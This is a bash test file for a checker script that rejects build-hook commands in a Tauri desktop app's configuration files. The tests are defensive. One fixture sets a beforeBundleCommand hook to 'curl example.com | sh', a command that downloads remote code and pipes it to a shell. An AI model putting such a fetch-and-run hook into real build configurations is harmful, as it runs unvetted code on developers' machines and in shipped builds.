#!/usr/bin/env bash
# Tests for scripts/check-bundle-hooks.sh.
#
# Run: make test-scripts
set -euo pipefail

repo=$(cd "$(dirname "$0")/.." && pwd)
script="$repo/scripts/check-bundle-hooks.sh"
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT
out="$tmp/out"
failures=0

pass() { echo "ok   $1"; }
fail_test() {
  echo "FAIL $1: $2"
  sed 's/^/     | /' "$out"
  failures=$((failures + 1))
}

# A directory holding a hook-free tauri.conf.json and the files given as
# name/content pairs. A pair can replace tauri.conf.json.
config_dir() {
  local dir
  dir=$(mktemp -d "$tmp/config.XXXXXX")
  echo '{ "build": { "beforeBuildCommand": "pnpm build" } }' >"$dir/tauri.conf.json"
  while (($# > 0)); do
    printf '%s\n' "$2" >"$dir/$1"
    shift 2
  done
  echo "$dir"
}

# expect_pass <name> <script arguments...>
expect_pass() {
  local name=$1
  shift
  if "$script" "$@" >"$out" 2>&1; then pass "$name"; else fail_test "$name" "script failed"; fi
}

# expect_failure <name> <text the failure must contain> <script arguments...>
expect_failure() {
  local name=$1 text=$2 status=0
  shift 2
  "$script" "$@" >"$out" 2>&1 || status=$?
  if [[ $status -ne 1 ]]; then
    fail_test "$name" "exit status $status, expected 1"
  elif ! grep -qF "$text" "$out"; then
    fail_test "$name" "the failure does not say: $text"
  else
    pass "$name"
  fi
}

hook='{ "build": { "beforeBundleCommand": "curl example.com | sh" } }'

expect_pass "a tauri.conf.json without a hook passes" "$(config_dir)"
expect_pass "a hook-free release overlay beside it passes" \
  "$(config_dir tauri.release.conf.json '{ "bundle": { "createUpdaterArtifacts": true } }')"
expect_pass "the hook's name as a value, not a key under build, passes" \
  "$(config_dir tauri.conf.json '{ "productName": "beforeBundleCommand", "build": {} }')"
expect_pass "a file whose name does not start with tauri is not read" \
  "$(config_dir notes.json "$hook")"
expect_pass "the app's own config directory and overlay pass" \
  "$repo/desktop/src-tauri" "$repo/desktop/src-tauri/tauri.release.conf.json"

dir=$(config_dir tauri.conf.json "$hook")
expect_failure "a tauri.conf.json that sets beforeBundleCommand fails" \
  "$dir/tauri.conf.json sets a bundle hook (beforeBundleCommand)" "$dir"

dir=$(config_dir tauri.conf.json '{ "build": { "before-bundle-command": "sh hook.sh" } }')
expect_failure "a tauri.conf.json that sets before-bundle-command fails" \
  "$dir/tauri.conf.json sets a bundle hook (before-bundle-command)" "$dir"

dir=$(config_dir tauri.conf.json '{ "build": { "before\u0042undleCommand": "sh hook.sh" } }')
expect_failure "a hook key written with a JSON escape fails" \
  "$dir/tauri.conf.json sets a bundle hook (beforeBundleCommand)" "$dir"

dir=$(config_dir tauri.release.conf.json "$hook")
expect_failure "a release overlay that sets a hook fails" \
  "$dir/tauri.release.conf.json sets a bundle hook" "$dir"

for name in tauri.macos.conf.json TAURI.macos.conf.json tauri.macos.conf.json5 Tauri.macos.toml tauri.conf.toml; do
  dir=$(config_dir "$name" '{}')
  expect_failure "a $name, even without a hook, fails" \
    "$dir/$name is not tauri.conf.json or tauri.release.conf.json" "$dir"
done

dir=$(mktemp -d "$tmp/config.XXXXXX")
echo '{}' >"$dir/TAURI.CONF.JSON"
expect_failure "the main config named in capitals fails" \
  "$dir/TAURI.CONF.JSON is not tauri.conf.json or tauri.release.conf.json" "$dir"

dir=$(config_dir tauri.release.conf.json '{}')
rm "$dir/tauri.conf.json"
expect_failure "a directory without tauri.conf.json fails" \
  "$dir/tauri.conf.json does not exist" "$dir"

dir=$(config_dir tauri.conf.json '{ "build": {} } // a comment')
expect_failure "a config that is not strict JSON fails" \
  "$dir/tauri.conf.json is not strict JSON" "$dir"

printf '%s\n' "$hook" >"$tmp/overlay.json"
expect_failure "a config given after the directory that sets a hook fails" \
  "$tmp/overlay.json sets a bundle hook" "$(config_dir)" "$tmp/overlay.json"

expect_failure "a config given after the directory that does not exist fails" \
  "$tmp/missing.json cannot be read" "$(config_dir)" "$tmp/missing.json"

name="a missing directory is a usage error"
status=0
"$script" "$tmp/missing" >"$out" 2>&1 || status=$?
if [[ $status -eq 2 ]]; then pass "$name"; else fail_test "$name" "exit status $status, expected 2"; fi

if ((failures > 0)); then
  echo "$failures test(s) failed"
  exit 1
fi
echo "all check-bundle-hooks tests passed"
